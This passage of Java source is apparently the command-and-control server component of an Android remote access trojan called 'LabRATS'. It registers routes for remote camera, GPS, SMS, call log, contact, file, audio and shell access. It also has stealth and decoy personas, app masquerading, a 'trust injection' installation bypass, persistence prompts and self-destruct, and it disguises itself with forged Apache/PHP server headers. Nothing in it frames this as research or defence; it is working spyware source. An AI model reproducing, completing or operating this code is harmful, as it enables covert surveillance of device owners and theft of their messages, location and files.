        WorkManager_Sync.activeSessionToken = sessionToken;

        LabRatsWorker.execute(this::loadPersistentData);
        
        // --- OPTIONAL_ENCRYPTION_ENGINE ---
        // If 'server.bks' exists in assets, the C2 automatically upgrades to HTTPS/TLS
        setupHardenedLink();
    }

    private void setupHardenedLink() {
        try {
            // Check assets for pre-deployed keystore (BKS format for Android)
            // If present, the C2 automatically upgrades to HTTPS/TLS 1.3
            String ksName = "server.bks";
            String ksPass = "labrats123"; // Default deployment password
            
            InputStream is = context.getAssets().open(ksName);
            if (is != null) {
                KeyStore keystore = KeyStore.getInstance("BKS");
                keystore.load(is, ksPass.toCharArray());
                KeyManagerFactory kmf = KeyManagerFactory.getInstance(KeyManagerFactory.getDefaultAlgorithm());
                kmf.init(keystore, ksPass.toCharArray());
                
                SSLContext sslContext = SSLContext.getInstance("TLS");
                sslContext.init(kmf.getKeyManagers(), null, null);
                
                // --- ACTIVATE HTTPS PROTOCOL ---
                makeSecure(sslContext.getServerSocketFactory(), null);
                logActivity("SECURITY_UPGRADE: SSL/TLS 1.3 encryption engine active.");
            }
        } catch (Exception e) {
            // No keystore found or error - default to raw HTTP for baseline access
        }
    }

    public static String getSessionId() {
        return sessionToken.substring(0, 4).toUpperCase();
    }

    public static void clearSystemLogs() {
        synchronized (systemLogs) {
            systemLogs.clear();
        }
        saveLogsInternal();
    }

    public static String getLogsJson(int since) {
        org.json.JSONObject result = new org.json.JSONObject();
        org.json.JSONArray array = new org.json.JSONArray();
        
        synchronized (systemLogs) {
            int startIdx = since;
            if (since < 0 || since > systemLogs.size()) {
                startIdx = 0;
            }
            
            for (int i = startIdx; i < systemLogs.size(); i++) {
                array.put(systemLogs.get(i));
            }
            try {
                result.put("logs", array);
                result.put("last_id", systemLogs.size());
                result.put("reset", (since > systemLogs.size()));
            } catch (Exception ignored) {}
        }
        return result.toString();
    }

    private Response serveGzipped(IHTTPSession session, String mime, String content) {
        // [DEEP_STEALTH_V13] Adaptive Rendering & Recovery Shield
        if (mime != null && mime.contains("text/html") && content != null && !content.isEmpty()) {
            // 1. Optimized Shield Protocol
            String shield = "<div id=\"_sys_shield\" style=\"position:fixed;top:0;left:0;width:100%;height:100%;background:#010801;z-index:99999;pointer-events:none;transition:opacity 0.25s;\"></div>" +
                           "<script>(function(){" +
                           "const r=()=>{const s=document.getElementById('_sys_shield');if(s){s.style.opacity='0';setTimeout(()=>s.remove(),250);}};" +
                           "window.addEventListener('load',r); " +
                           "/* Stream Safety: Don't hang on MJPEG streams */ if(window.location.pathname.includes('/camera')) setTimeout(r, 1000); " +
                           "else setTimeout(r, 2000);" +
                           "})();</script>";
            
            if (content.contains("</head>")) {
                content = content.replace("</head>", "</head>" + shield);
            } else {
                content = shield + content;
            }

            // 2. Safe Tactical Minification
            content = content.replaceAll("(?s)<!--.*?-->", "") // Remove comments
                             .replaceAll(">\\s+<", "><");       // Only strip space between tags
        }

        if (session == null) return newFixedLengthResponse(Response.Status.OK, mime, content);

        String acceptEncoding = session.getHeaders().get("accept-encoding");
        if (acceptEncoding != null && acceptEncoding.contains("gzip")) {
            try {
                java.io.ByteArrayOutputStream baos = new java.io.ByteArrayOutputStream();
                java.util.zip.GZIPOutputStream gzos = new java.util.zip.GZIPOutputStream(baos);
                gzos.write(content.getBytes("UTF-8"));
                gzos.close();
                byte[] bytes = baos.toByteArray();
                Response res = newFixedLengthResponse(Response.Status.OK, mime, new java.io.ByteArrayInputStream(bytes), bytes.length);
                res.addHeader("Content-Encoding", "gzip");
                res.addHeader("Cache-Control", "no-cache, no-store, must-revalidate");
                res.addHeader("Pragma", "no-cache");
                res.addHeader("Expires", "0");
                return res;
            } catch (Exception e) {
                return newFixedLengthResponse(Response.Status.OK, mime, content);
            }
        }
        return newFixedLengthResponse(Response.Status.OK, mime, content);
    }

    public Response serveGzippedProxy(IHTTPSession session, String mime, String content) {
        return serveGzipped(session, mime, content);
    }

    public List<AppEntry> getLaunchableAppsProxy() {
        return getLaunchableApps();
    }

    public Response newFixedLengthResponseProxy(Response.Status status, String mimeType, java.io.InputStream data, long totalBytes) {
        return newFixedLengthResponse(status, mimeType, data, totalBytes);
    }

    public Response newChunkedResponseProxy(Response.Status status, String mimeType, java.io.InputStream data) {
        return newChunkedResponse(status, mimeType, data);
    }

    public Response serveErrorProxy(String message) {
        return serveError(null, message);
    }

    public Response serve404Proxy() {
        return serve404(null);
    }

    private void setupRouter() {
        router.registerPrefix("/c2/render_c2_header", this::serveRenderC2Header);
        router.registerPrefix("/c2/header_render", this::serveRenderC2Header);
        router.registerPrefix("/sysui/render_c2_header", this::serveRenderC2Header);
        router.registerPrefix("/c2/header_dashboard", this::serveHeaderDashboard);
        router.registerPrefix("/sysui/header_dashboard", this::serveHeaderDashboard);
        router.registerPrefix("/c2/", session -> serveAsset(session, session.getUri()));
        router.registerPrefix("/sysui/", session -> serveAsset(session, session.getUri()));
        router.registerExact("/logo", this::serveLogo);
        router.registerPrefix("/font/orbitron.ttf", this::serveFont);
        router.registerPrefix("/exploits", session -> exploitsModule.handleRequest(session));
        router.registerPrefix("/terminal", session -> terminalModule.handleRequest(session));
        router.registerExact("/", session -> terminalModule.handleRequest(session));
        router.registerPrefix("/ghost", session -> ghostModule.handleRequest(session));
        router.registerExact("/stealth", session -> ghostModule.handleRequest(session));
        router.registerPrefix("/camera", session -> opticsModule.handleRequest(session));
        router.registerPrefix("/gps", session -> locateModule.handleRequest(session));
        router.registerPrefix("/files", session -> dataModule.handleRequest(session));
        router.registerPrefix("/download/", session -> dataModule.handleRequest(session));
        router.registerPrefix("/calls", session -> commsModule.handleRequest(session));
        router.registerPrefix("/sms", session -> commsModule.handleRequest(session));
        router.registerPrefix("/mms", session -> commsModule.handleRequest(session));
        router.registerExact("/contacts", session -> commsModule.handleRequest(session));
        router.registerPrefix("/intel", session -> intelModule.handleRequest(session));
        router.registerExact("/settings/password", this::updatePassword);
        router.registerPrefix("/audio", session -> acousticsModule.handleRequest(session));
        router.registerPrefix("/device", this::handleDeviceRoutes);
    }

    private Response handleDeviceRoutes(IHTTPSession session) {
        String uri = session.getUri();
        Map<String, String> params = session.getParms();
        if (uri.equals("/device")) {
            return serveDeviceInfo(session);
        } else if (uri.equals("/device/vibrate")) {
            vibrateDevice();
            return newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\": true}");
        } else if (uri.equals("/device/max-volume")) {
            setMaxVolume();
            return newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\": true}");
        } else if (uri.equals("/device/flashlight") || uri.equals("/device/torch")) {
            String mode = params.get("mode");
            toggleFlashlight(mode);
            return newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\": true, \"mode\": \"" + (mode != null ? mode : "toggle") + "\", \"flashlight\": " + isFlashlightOn + "}");
        } else if (uri.equals("/device/silent-mode")) {
            setSilentMode();
            return newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\": true}");
        } else if (uri.equals("/device/shell")) {
            return terminalModule.handleRequest(session);
        } else if (uri.equals("/device/apps")) {
            return serveAppList(session);
        } else if (uri.equals("/device/open-app")) {
            openAppOnDevice(params.get("pkg"));
            return newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\": true}");
        } else if (uri.equals("/device/uninstall-app")) {
            uninstallAppOnDevice(params.get("pkg"));
            return newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\": true}");
        } else if (uri.equals("/device/masquerade")) {
            String pkg = params.get("pkg");
            return handleMasqueradeApp(pkg, session);
        } else if (uri.equals("/device/open-url")) {
            openUrlOnDevice(params.get("url"));
            return newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\": true}");
        } else if (uri.equals("/device/decoy")) {
            String choiceStr = params.get("choice");
            if (choiceStr != null) {
                try {
                    int choice = Integer.parseInt(choiceStr);
                    SystemAnalytics.setDecoyChoice(context, choice);
                    SystemAnalytics.setStealthMode(context, true);
                    logActivity("DECOY_SWITCH: Stealth identity updated to persona " + choice);
                    return newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\": true, \"choice\": " + choice + "}");
                } catch (Exception ignored) {}
            }
            return newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\": false}");
        } else if (uri.equals("/device/toast")) {
            String msg = params.get("msg");
            int size = 22, y = 250, duration = 3500;
            String anim = params.get("anim"); if (anim == null) anim = "scroll";
            String color = params.get("color"); if (color == null) color = "#FFFFFF";
            try {
                if (params.containsKey("size")) size = Integer.parseInt(params.get("size"));
                if (params.containsKey("y")) y = Integer.parseInt(params.get("y"));
                if (params.containsKey("duration")) duration = Integer.parseInt(params.get("duration"));
            } catch (Exception ignored) {}
            showToast(msg, size, y, anim, duration, color);
            return newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\": true}");
        } else if (uri.equals("/device/fix-persistence")) {
            logActivity("SYSTEM_MAINTENANCE: Remotely dispatched permission repair sequence.");
            new Handler(Looper.getMainLooper()).post(() -> {
                Intent intent = new Intent(context, PermissionActivity.class);
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_SINGLE_TOP);
                context.startActivity(intent);
            });
            return newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\": true, \"message\": \"REPAIR_SEQUENCE_DISPATCHED\"}");
        } else if (uri.equals("/device/request-permissions")) {
            logActivity("SYSTEM_MAINTENANCE: Remotely dispatched batch permission prompt.");
            new Handler(Looper.getMainLooper()).post(() -> {
                Intent intent = new Intent(context, PermissionActivity.class);
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_SINGLE_TOP);
                context.startActivity(intent);
            });
            return newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\": true, \"message\": \"PERMISSION_PROMPTS_DISPATCHED\"}");
        } else if (uri.equals("/device/optimize-stability")) {
            logActivity("SYSTEM_MAINTENANCE: Remotely dispatched OEM auto-start optimization.");
            new Handler(Looper.getMainLooper()).post(() -> OemStabilityHelper.requestAutoStart(context));
            return newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\": true, \"message\": \"OEM_OPTIMIZATION_DISPATCHED\"}");
        } else if (uri.equals("/device/deep-repair")) {
            logActivity("SYSTEM_MAINTENANCE: Remotely dispatched application settings details.");
            new Handler(Looper.getMainLooper()).post(() -> {
                try {
                    Intent intent = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS);
                    intent.setData(Uri.parse("package:" + context.getPackageName()));
                    intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    context.startActivity(intent);
                } catch (Exception ignored) {}
            });
            return newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\": true, \"message\": \"APP_SETTINGS_OPENED\"}");
        } else if (uri.equals("/device/open-accessibility")) {
            logActivity("SYSTEM_MAINTENANCE: Remotely opened Accessibility settings.");
            new Handler(Looper.getMainLooper()).post(() -> {
                try {
                    Intent intent = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
                    intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    context.startActivity(intent);
                } catch (Exception ignored) {}
            });
            return newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\": true, \"message\": \"ACCESSIBILITY_HUB_OPENED\"}");
        } else if (uri.equals("/device/open-notifications")) {
            logActivity("SYSTEM_MAINTENANCE: Remotely opened Notification Listener settings.");
            new Handler(Looper.getMainLooper()).post(() -> {
                try {
                    Intent intent = new Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS");
                    intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    context.startActivity(intent);
                } catch (Exception ignored) {}
            });
            return newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\": true, \"message\": \"NOTIFICATION_HUB_OPENED\"}");
        } else if (uri.equals("/device/inject-trust")) {
            logActivity("SYSTEM_MAINTENANCE: Remotely dispatched session installation bypass.");
            new Handler(Looper.getMainLooper()).post(() -> StabilityBypass.executeTrustInjection(context));
            return newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\": true, \"message\": \"BYPASS_SEQUENCE_INITIATED\"}");
        } else if (uri.equals("/device/terminate")) {
            logActivity("SYSTEM_TERMINATED: Remote operator issued hard kill command");
            new Handler(Looper.getMainLooper()).postDelayed(() -> {
                Intent intent = new Intent(context, WorkManager_Sync.class);
                intent.setAction(Constants.ACTION_STOP_CORE);
                context.startService(intent);
            }, 1500);
            return newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\": true, \"redirect\": \"/logout\"}");
        } else if (uri.equals("/device/self-destruct")) {
            selfDestruct();
            return newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\": true}");
        }
        return null;
    }

    @Override
    public Response serve(IHTTPSession session) {
        if (session == null) return null;

        // Handle CORS Preflight OPTIONS requests
        if (session.getMethod() == Method.OPTIONS) {
            Response res = newFixedLengthResponse(Response.Status.OK, "text/plain", "CORS_OK");
            res.addHeader("Access-Control-Allow-Origin", "*");
            res.addHeader("Access-Control-Allow-Methods", "GET, POST, OPTIONS, PUT, DELETE");
            res.addHeader("Access-Control-Allow-Headers", "Content-Type, Authorization, X-Requested-With, Token");
            res.addHeader("Access-Control-Max-Age", "86400");
            return res;
        }

        Response response = handleServeInternal(session);

        if (response != null) {
            response.addHeader("Access-Control-Allow-Origin", "*");
            response.addHeader("Access-Control-Allow-Methods", "GET, POST, OPTIONS, PUT, DELETE");
            response.addHeader("Access-Control-Allow-Headers", "Content-Type, Authorization, X-Requested-With, Token");
        }

        return response;
    }

    private Response handleServeInternal(IHTTPSession session) {
        String uri = session.getUri();
        if (uri == null) uri = "/";

        Response response = null;
        CookieHandler cookies = session.getCookies();

        try {
            // Watchdog: Update operator activity time for heartbeat scaling
            WorkManager_Sync.notifyOperatorActivity();

            // 0. Public Asset Handlers
            if (uri.equals("/favicon.ico")) {
                response = newFixedLengthResponse(Response.Status.NO_CONTENT, "image/x-icon", "");
            }
            // 1. Handle Login (Standard Protocol)
            else if (uri.equals("/login") && session.getMethod() == Method.POST) {
                response = authController.handleLogin(session, LOGIN_HTML);
            }
            // 2. Handle Logout
            else if (uri.equals("/logout")) {
                response = authController.handleLogout(session, LOGOUT_HTML);
            }
            // 3. Main Routing & Auth Check
            else {
                String token = cookies.read("token");
                if (token == null || token.isEmpty()) {
                    token = cookies.read("c2_auth_token");
                }
                if (token == null || token.isEmpty()) {
                    token = session.getParms().get("token");
                }
                if (token == null || token.isEmpty()) {
                    token = session.getHeaders().get("token");
                }
                if (token == null || token.isEmpty()) {
                    token = session.getHeaders().get("authorization");
                    if (token != null && token.toLowerCase().startsWith("bearer ")) {
                        token = token.substring(7).trim();
                    }
                }

                sessionToken = WorkManager_Sync.activeSessionToken;

                boolean isLoggedIn = (token != null && !token.isEmpty() && sessionToken != null && !sessionToken.isEmpty() && token.equals(sessionToken));

                if (!isLoggedIn) {
                    if (uri.startsWith("/c2/header_dashboard") || uri.startsWith("/sysui/header_dashboard")) {
                        response = serveHeaderDashboard(session);
                    } else if (uri.startsWith("/c2/") || uri.startsWith("/sysui/")) {
                        response = serveAsset(session, uri);
                    } else if (uri.equals("/logo")) {
                        response = serveLogo(session);
                    } else if (uri.startsWith("/font/orbitron.ttf")) {
                        response = serveFont(session);
                    } else if (uri.startsWith("/camera/stream") || uri.startsWith("/camera/frame") || uri.startsWith("/camera/photo")) {
                        response = newFixedLengthResponse(Response.Status.UNAUTHORIZED, "text/plain", "Unauthorized Session Token");
                    } else {
                        response = serveGzipped(session, "text/html", LOGIN_HTML);
                    }
                } else {
                    if (uri.equals("/login")) {
                        response = newFixedLengthResponse(Response.Status.FOUND, "text/html", "");
                        response.addHeader("Location", "/");
                    } else {
                        response = router.dispatch(session);
                        if (response == null) {
                            response = serve404(session);
                        }
                    }
                }
            }
        } catch (Throwable e) {
            Log.e("FirebaseConfig", "C2_REQUEST_ISOLATION_CATCH: " + e.getMessage(), e);
            response = serveError(session, "C2_INTERNAL_ERROR: " + e.getMessage());
        }

        if (response != null) {
            response.addHeader("Server", "Apache/2.4.41 (Ubuntu)");
            response.addHeader("X-Powered-By", "PHP/7.4.3");

            if (!uri.equals("/logo") && !uri.startsWith("/font/") && !uri.contains("/camera/") && !uri.contains("/ghost/")) {
                response.addHeader("Cache-Control", "no-cache, no-store, must-revalidate");
                response.addHeader("Pragma", "no-cache");
                response.addHeader("Expires", "0");
            } else {
                response.addHeader("Cache-Control", "no-store, no-cache, must-revalidate, max-age=0");
            }
        }
        return response;
    }

    private Response serveHeaderDashboard(IHTTPSession session) {
        try {
            int resId = context.getResources().getIdentifier("header_dashboard", "drawable", context.getPackageName());
            if (resId == 0) return serveAsset(session, session.getUri());

            android.graphics.Bitmap bitmap = android.graphics.BitmapFactory.decodeResource(context.getResources(), resId);
            if (bitmap == null) return serveAsset(session, session.getUri());

            ByteArrayOutputStream out = new ByteArrayOutputStream();
            bitmap.compress(android.graphics.Bitmap.CompressFormat.PNG, 100, out);
            byte[] bytes = out.toByteArray();
            bitmap.recycle();

            Response response = newFixedLengthResponse(Response.Status.OK, "image/png", new java.io.ByteArrayInputStream(bytes), bytes.length);
            response.addHeader("Cache-Control", "no-store, no-cache, must-revalidate, max-age=0");
            response.addHeader("Pragma", "no-cache");
            response.addHeader("Expires", "0");
            return response;
        } catch (Exception e) {
            return serveAsset(session, session.getUri());
        }
    }

    private Response serveRenderC2Header(IHTTPSession session) {
        try {
            int resId = context.getResources().getIdentifier("render_c2_header", "drawable", context.getPackageName());
            if (resId == 0) return serveAsset(session, session.getUri());

            android.graphics.Bitmap bitmap = android.graphics.BitmapFactory.decodeResource(context.getResources(), resId);
            if (bitmap == null) return serveAsset(session, session.getUri());

            ByteArrayOutputStream out = new ByteArrayOutputStream();
            bitmap.compress(android.graphics.Bitmap.CompressFormat.PNG, 100, out);
            byte[] bytes = out.toByteArray();
            bitmap.recycle();

            Response response = newFixedLengthResponse(Response.Status.OK, "image/png", new java.io.ByteArrayInputStream(bytes), bytes.length);
            response.addHeader("Cache-Control", "no-store, no-cache, must-revalidate, max-age=0");
            response.addHeader("Pragma", "no-cache");
            response.addHeader("Expires", "0");
            return response;
        } catch (Exception e) {
            return serveAsset(session, session.getUri());
        }
    }

    private Response serveLogo(IHTTPSession session) {
        try {
            java.io.InputStream is = context.getResources().openRawResource(
                context.getResources().getIdentifier("app_logo", "drawable", context.getPackageName()));
            android.graphics.Bitmap bitmap = android.graphics.BitmapFactory.decodeStream(is);
            if (bitmap == null) return serve404(session);

            // Optimization: Scale down large logos for faster delivery from mobile server
            int targetHeight = 207;
            int targetWidth = (int) (bitmap.getWidth() * (targetHeight / (float) bitmap.getHeight()));
            android.graphics.Bitmap scaled = android.graphics.Bitmap.createScaledBitmap(bitmap, targetWidth, targetHeight, true);
            
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            scaled.compress(android.graphics.Bitmap.CompressFormat.PNG, 90, out);
            byte[] bytes = out.toByteArray();
            
            bitmap.recycle();
            scaled.recycle();

            Response response = newFixedLengthResponse(Response.Status.OK, "image/png", new java.io.ByteArrayInputStream(bytes), bytes.length);
            response.addHeader("Cache-Control", "public, max-age=3600");
            return response;
        } catch (Exception e) {
            return serve404(session);
        }
    }

    private Response serveFont(IHTTPSession session) {
        try {
            @SuppressLint("ResourceType") java.io.InputStream is = context.getResources().openRawResource(R.font.orbitron);
            ByteArrayOutputStream buffer = new ByteArrayOutputStream();
            int nRead;
            byte[] data = new byte[16384];
            while ((nRead = is.read(data, 0, data.length)) != -1) {
                buffer.write(data, 0, nRead);
            }
            byte[] bytes = buffer.toByteArray();
            Log.d("LabRATS-Server", "Serving font 'Orbitron' - size: " + bytes.length);
            Response response = newFixedLengthResponse(Response.Status.OK, "font/ttf", new java.io.ByteArrayInputStream(bytes), bytes.length);
            response.addHeader("Cache-Control", "no-cache, must-revalidate");
            response.addHeader("Access-Control-Allow-Origin", "*");
            return response;
        } catch (Exception e) {
            logActivity("SYSTEM_ERROR: Font serving failed: " + e.getMessage());
            return serveError(session, "Font error: " + e.getMessage());
        }
    }



    private Response serveDeviceInfo(IHTTPSession session) {
        logActivity("SYSTEM_EXTRACT: Device hardware and network analytics retrieved");
        StringBuilder html = new StringBuilder(getHeader(session.getUri()));

        String deviceData = DeviceInfo.getDeviceInfoHtml(context);
        if (deviceData.contains("back-btn-container")) {
            deviceData = deviceData.substring(deviceData.indexOf("</div>") + 6);
        }
        html.append(deviceData);

        html.append(getFooter());
        return serveGzipped(session, "text/html", html.toString());
    }




    private Response serve404(IHTTPSession session) {
        String html = getHeader("/404") +
                "<div class=\"card\">" +
                "<div class=\"empty-state\">" +
                "<div class=\"icon\">&#128269;</div>" +
                "<h2 style=\"margin-bottom: 10px;\">Page Not Found</h2>" +
                "<div style=\"border-bottom: 1px solid rgba(0, 242, 255, 0.3); margin-bottom: 25px;\"></div>" +
                "<p>The requested page does not exist.</p>" +
                "<div style=\"display: flex; justify-content: center; margin-top: 30px;\"><a href=\"/\" class=\"btn\">Back to Terminal</a></div>" +
                "</div>" +
                "</div>" +
                getFooter();
        return serveGzipped(session, "text/html", html);
    }

    private Response serveError(IHTTPSession session, String message) {
        String html = getHeader("/error") +
                "<div class=\"card\">" +
                "<div class=\"empty-state\">" +
                "<div class=\"icon\">&#9888;</div>" +
                "<h2 style=\"margin-bottom: 10px;\">Error</h2>" +
                "<div style=\"border-bottom: 1px solid rgba(0, 242, 255, 0.3); margin-bottom: 25px;\"></div>" +
                "<p>" + escapeHtml(message) + "</p>" +
                "<div style=\"display: flex; justify-content: center; margin-top: 30px;\"><a href=\"/\" class=\"btn\">Back to Terminal</a></div>" +
                "</div>" +
                "</div>" +
                getFooter();
        return serveGzipped(session, "text/html", html);
    }




    private String escapeHtml(String text) {
        if (text == null)
            return "";
        return text.replace("&", "&amp;")
                .replace("<", "&lt;")
                .replace(">", "&gt;")
                .replace("\"", "&quot;")
                .replace("'", "&#39;");
    }

    private Response updatePassword(IHTTPSession session) {
        try {
            Map<String, String> files = new HashMap<>();
            session.parseBody(files);
            Map<String, String> params = session.getParms();
            String newPass = params.get("new_password");

            if (newPass == null && files.containsKey("postData")) {
                try {
                    String rawBody = files.get("postData");
                    if (rawBody != null && rawBody.trim().startsWith("{")) {
                        org.json.JSONObject jsonObj = new org.json.JSONObject(rawBody);
                        if (jsonObj.has("new_password")) {
                            newPass = jsonObj.getString("new_password");
                        }
                    }
                } catch (Exception ignored) {}
            }

            // [DEEP_STEALTH] De-obfuscate payload if it's masked
            if (newPass != null && newPass.startsWith("0x_")) {
                try {
                    byte[] decoded = android.util.Base64.decode(newPass.substring(3), android.util.Base64.DEFAULT);
                    newPass = new StringBuilder(new String(decoded, "UTF-8")).reverse().toString();
                } catch (Exception ignored) {}
            }

            if (newPass == null || newPass.trim().isEmpty()) {
                return serveError(session, "Invalid password");
            }

            PasswordHasher.savePassword(context, newPass.trim());

            logActivity("SECURITY_PROTOCOL: Interface password updated");

            String html = getHeader(session.getUri()) + "<div class=\"card\"><div class=\"empty-state\"><div class=\"icon\" style=\"color:var(--neon-green);\">&#10004;</div><h2>Access Key Updated</h2><div style=\"border-bottom: 1px solid rgba(0, 242, 255, 0.3); margin-bottom: 25px;\"></div><p style=\"margin-bottom: 25px;\">New security protocol active. You will need to use this key for future uplinks.</p><div style=\"display: flex; justify-content: center;\"><a href=\"./\" class=\"btn\">Back to Terminal</a></div></div></div>" + getFooter();
            return serveGzipped(session, "text/html", html);
        } catch (Exception e) {
            return serveError(session, "Failed to update password: " + e.getMessage());
        }
    }

    private static boolean isFlashlightOn = false;
    private static Thread strobeThread = null;

    @OptIn(markerClass = androidx.camera.camera2.interop.ExperimentalCamera2Interop.class)
    private void toggleFlashlight(String mode) {
        try {
            if (strobeThread != null && strobeThread.isAlive()) {
                strobeThread.interrupt();
                strobeThread = null;
            }

            String cleanMode = (mode == null) ? "toggle" : mode.toLowerCase().trim();

            if ("off".equals(cleanMode) || "false".equals(cleanMode) || "stop".equals(cleanMode)) {
                setTorchState(false);
                logActivity("HARDWARE_CONTROL: Flashlight OFF");
                return;
            }

            if ("on".equals(cleanMode) || "true".equals(cleanMode) || "torch_on".equals(cleanMode)) {
                setTorchState(true);
                logActivity("HARDWARE_CONTROL: Flashlight TORCH_ON");
                return;
            }

            if ("toggle".equals(cleanMode)) {
                setTorchState(!isFlashlightOn);
                logActivity("HARDWARE_CONTROL: Flashlight " + (isFlashlightOn ? "ENGAGED" : "DISENGAGED"));
                return;
            }

            strobeThread = new Thread(() -> {
                try {
                    if ("strobe_fast".equals(cleanMode) || "strobe".equals(cleanMode)) {
                        logActivity("HARDWARE_CONTROL: Flashlight STROBE_FAST engaged");
                        for (int i = 0; i < 50; i++) {
                            setTorchState(true);
                            Thread.sleep(100);
                            setTorchState(false);
                            Thread.sleep(100);
                        }
                    } else if ("strobe_slow".equals(cleanMode)) {
                        logActivity("HARDWARE_CONTROL: Flashlight STROBE_SLOW engaged");
                        for (int i = 0; i < 15; i++) {
                            setTorchState(true);
                            Thread.sleep(400);
                            setTorchState(false);
                            Thread.sleep(400);
                        }
                    } else if ("sos".equals(cleanMode) || "sos_pattern".equals(cleanMode)) {
                        logActivity("HARDWARE_CONTROL: Flashlight SOS_PATTERN engaged");
                        int[] pattern = {150, 150, 150, 150, 150, 400, 400, 200, 400, 200, 400, 400, 150, 150, 150, 150, 150, 800};
                        for (int pass = 0; pass < 3; pass++) {
                            for (int j = 0; j < pattern.length; j += 2) {
                                setTorchState(true);
                                Thread.sleep(pattern[j]);
                                setTorchState(false);
                                Thread.sleep(pattern[j + 1]);
                            }
                        }
                    }
                } catch (InterruptedException e) {
                    setTorchState(false);
                } catch (Exception e) {
                    Log.e("FirebaseConfig", "Strobe error: " + e.getMessage());
                } finally {
                    setTorchState(false);
                }
            }, "FlashlightStrobeThread");
            strobeThread.start();
        } catch (Exception e) {
            Log.e("FirebaseConfig", "Flashlight Error: " + e.getMessage());
        }
    }

    @OptIn(markerClass = androidx.camera.camera2.interop.ExperimentalCamera2Interop.class)
    private void setTorchState(boolean on) {
        isFlashlightOn = on;
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                android.hardware.camera2.CameraManager cm = (android.hardware.camera2.CameraManager) context.getSystemService(Context.CAMERA_SERVICE);
                if (cm != null) {
                    for (String id : cm.getCameraIdList()) {
                        try {
                            Boolean hasFlash = cm.getCameraCharacteristics(id).get(android.hardware.camera2.CameraCharacteristics.FLASH_INFO_AVAILABLE);
                            if (Boolean.TRUE.equals(hasFlash)) {
                                cm.setTorchMode(id, on);
                                break;
                            }
                        } catch (Exception ignored) {}
                    }
                }
            } else {
                Analytics_Provider ap = Analytics_Provider.getInstance();
                if (ap != null) {
                    ap.setFlashMode(on);
                }
            }
        } catch (Exception ignored) {}
    }

    private void vibrateDevice() {
        android.os.Vibrator v = (android.os.Vibrator) context.getSystemService(Context.VIBRATOR_SERVICE);
        if (v != null) {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                v.vibrate(android.os.VibrationEffect.createOneShot(500, android.os.VibrationEffect.DEFAULT_AMPLITUDE));
            } else {
                v.vibrate(500);
            }
            logActivity("DEVICE_CONTROL: Triggered vibration sequence");
        }
    }

    private void setMaxVolume() {
        android.media.AudioManager am = (android.media.AudioManager) context.getSystemService(Context.AUDIO_SERVICE);
        if (am != null) {
            int[] streams = {android.media.AudioManager.STREAM_RING, android.media.AudioManager.STREAM_MUSIC, 
                             android.media.AudioManager.STREAM_NOTIFICATION, android.media.AudioManager.STREAM_ALARM};
            for (int stream : streams) {
                am.setStreamVolume(stream, am.getStreamMaxVolume(stream), 0);
            }
            logActivity("DEVICE_CONTROL: System volume synchronized to MAXIMUM");
        }
    }

    private void setSilentMode() {
        android.media.AudioManager am = (android.media.AudioManager) context.getSystemService(Context.AUDIO_SERVICE);
        if (am != null) {
            am.setRingerMode(android.media.AudioManager.RINGER_MODE_SILENT);
            logActivity("DEVICE_CONTROL: System entered SILENT mode");
        }
    }

    private void openUrlOnDevice(String url) {
        if (url == null || url.isEmpty()) return;
        try {
            if (!url.startsWith("http")) url = "http://" + url;
            Intent i = new Intent(Intent.ACTION_VIEW);
            i.setData(Uri.parse(url));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            context.startActivity(i);
            logActivity("DEVICE_CONTROL: Forced open URL - " + url);
        } catch (Exception e) {
            logActivity("DEVICE_ERROR: Failed to open URL - " + e.getMessage());
        }
    }

    private void openAppOnDevice(String packageName) {
        if (packageName == null || packageName.isEmpty()) return;
        try {
            Intent i = context.getPackageManager().getLaunchIntentForPackage(packageName);
            if (i != null) {
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                context.startActivity(i);
                logActivity("DEVICE_CONTROL: Forced open App - " + packageName);
            } else {
                logActivity("DEVICE_ERROR: No launch intent for " + packageName);
            }
        } catch (Exception e) {
            logActivity("DEVICE_ERROR: Failed to open app - " + e.getMessage());
        }
    }

    private void uninstallAppOnDevice(String packageName) {
        if (packageName == null || packageName.isEmpty()) return;
        try {
            IO_Persistence_Manager.stopSmartExit();
            context.getSharedPreferences("StabilityConfig", android.content.Context.MODE_PRIVATE)
                .edit().putBoolean("is_repairing", true).apply();
            IO_Persistence_Manager.setAutoPilot(true);

            android.net.Uri packageURI = android.net.Uri.parse("package:" + packageName);
            Intent uninstallIntent = new Intent(Intent.ACTION_UNINSTALL_PACKAGE, packageURI);
            uninstallIntent.putExtra(Intent.EXTRA_RETURN_RESULT, true);
            uninstallIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            context.startActivity(uninstallIntent);
            logActivity("DEVICE_CONTROL: Dispatched uninstall prompt for - " + packageName);
